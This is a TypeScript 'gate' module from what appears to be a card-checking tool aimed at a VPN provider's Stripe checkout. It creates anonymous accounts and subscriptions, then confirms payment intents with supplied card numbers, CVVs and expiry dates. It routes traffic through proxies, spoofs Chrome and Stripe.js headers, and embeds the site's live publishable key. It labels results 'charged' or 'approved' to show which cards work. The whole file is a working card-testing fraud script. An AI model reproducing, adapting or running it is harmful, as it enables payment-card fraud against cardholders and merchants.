import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/stripe/responses";

const apiBase = "https://api.wiredogvpn.com";
const siteOrigin = "https://www.wiredogvpn.com";
const publishableKey =
  "pk_live_51TQaJjCDv25zNC3HyOQu5NgfqAkpiZaiMzBmDtLAlcUkJxhSQysIRt1Ggbj0W6iJQxgREpDaTZScBVL26ICECy1N00U9qDpC1y";
const stripeVersion = "2025-09-30.clover";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

function apiHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "*/*",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/json",
    origin: siteOrigin,
    pragma: "no-cache",
    referer: `${siteOrigin}/`,
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    "user-agent": userAgent,
    ...extra,
  };
}

function stripeHeaders(): Record<string, string> {
  return {
    accept: "application/json",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/x-www-form-urlencoded",
    origin: "https://js.stripe.com",
    pragma: "no-cache",
    referer: "https://js.stripe.com/",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    "user-agent": userAgent,
  };
}

function tokenCookie(headers: Headers): string | undefined {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (pair?.startsWith("token=")) {
      return pair;
    }
  }
  return undefined;
}

export const gate: GateModule = {
  command: "stw",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const registerResponse = await proxiedFetch(`${apiBase}/api/auth/register/anonymous`, {
        method: "POST",
        headers: apiHeaders(),
        body: JSON.stringify({ platform: "Website" }),
      });
      if (registerResponse.status >= 400) {
        return responses.error("Registration failed");
      }
      const registerPayload = (await registerResponse.json()) as Record<string, unknown>;
      const accountNumber =
        typeof registerPayload.accountNumber === "string"
          ? registerPayload.accountNumber.replace(/\s/g, "")
          : "";
      const cookie = tokenCookie(registerResponse.headers);
      if (!accountNumber || !cookie) {
        return responses.error("Registration incomplete");
      }

      const activateResponse = await proxiedFetch(`${apiBase}/api/auth/activate`, {
        method: "POST",
        headers: apiHeaders({ cookie }),
        body: JSON.stringify({ accountNumber }),
      });
      if (activateResponse.status >= 400) {
        return responses.error("Activation failed");
      }
      await activateResponse.text();

      const subscriptionResponse = await proxiedFetch(
        `${apiBase}/api/stripe/create-subscription`,
        {
          method: "POST",
          headers: apiHeaders({ cookie }),
          body: JSON.stringify({ billing: "1month" }),
        },
      );
      if (subscriptionResponse.status >= 400) {
        return responses.error("Subscription failed");
      }
      const subscriptionPayload = (await subscriptionResponse.json()) as Record<string, unknown>;
      const clientSecret =
        typeof subscriptionPayload.clientSecret === "string"
          ? subscriptionPayload.clientSecret
          : "";
      if (!clientSecret) {
        return responses.error("Subscription incomplete");
      }
      const intentId = clientSecret.split("_secret_")[0];
      if (!intentId) {
        return responses.error("Payment intent missing");
      }

      const form = new URLSearchParams();
      form.set("return_url", `${siteOrigin}/checkout?paymentSuccess=true`);
      form.set("payment_method_data[type]", "card");
      form.set("payment_method_data[card][number]", card.number);
      form.set("payment_method_data[card][cvc]", card.cvv);
      form.set("payment_method_data[card][exp_month]", String(card.month).padStart(2, "0"));
      form.set("payment_method_data[card][exp_year]", String(card.year).slice(-2));
      form.set("payment_method_data[guid]", "NA");
      form.set("payment_method_data[muid]", "NA");
      form.set("payment_method_data[sid]", "NA");
      form.set(
        "payment_method_data[payment_user_agent]",
        "stripe.js/b6a2d78e3a; stripe-js-v3/b6a2d78e3a; split-card-element",
      );
      form.set("payment_method_data[referrer]", siteOrigin);
      form.set("expected_payment_method_type", "card");
      form.set("use_stripe_sdk", "true");
      form.set("key", publishableKey);
      form.set("_stripe_version", stripeVersion);
      form.set("client_secret", clientSecret);

      const confirmResponse = await proxiedFetch(
        `https://api.stripe.com/v1/payment_intents/${intentId}/confirm`,
        {
          method: "POST",
          headers: stripeHeaders(),
          body: form.toString(),
        },
      );
      const confirmText = await confirmResponse.text();
      let confirmPayload: unknown;
      try {
        confirmPayload = JSON.parse(confirmText) as unknown;
      } catch {
        return responses.error("Invalid payment response");
      }

      if (confirmResponse.status === 200) {
        const record =
          confirmPayload && typeof confirmPayload === "object"
            ? (confirmPayload as Record<string, unknown>)
            : {};
        const status = typeof record.status === "string" ? record.status : "";
        if (status === "succeeded") {
          return responses.charged();
        }
        if (status === "requires_action" || status === "requires_confirmation") {
          return responses.approved("Authentication Required");
        }
        return classifyPayload(confirmPayload);
      }

      return classifyPayload(confirmPayload);
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
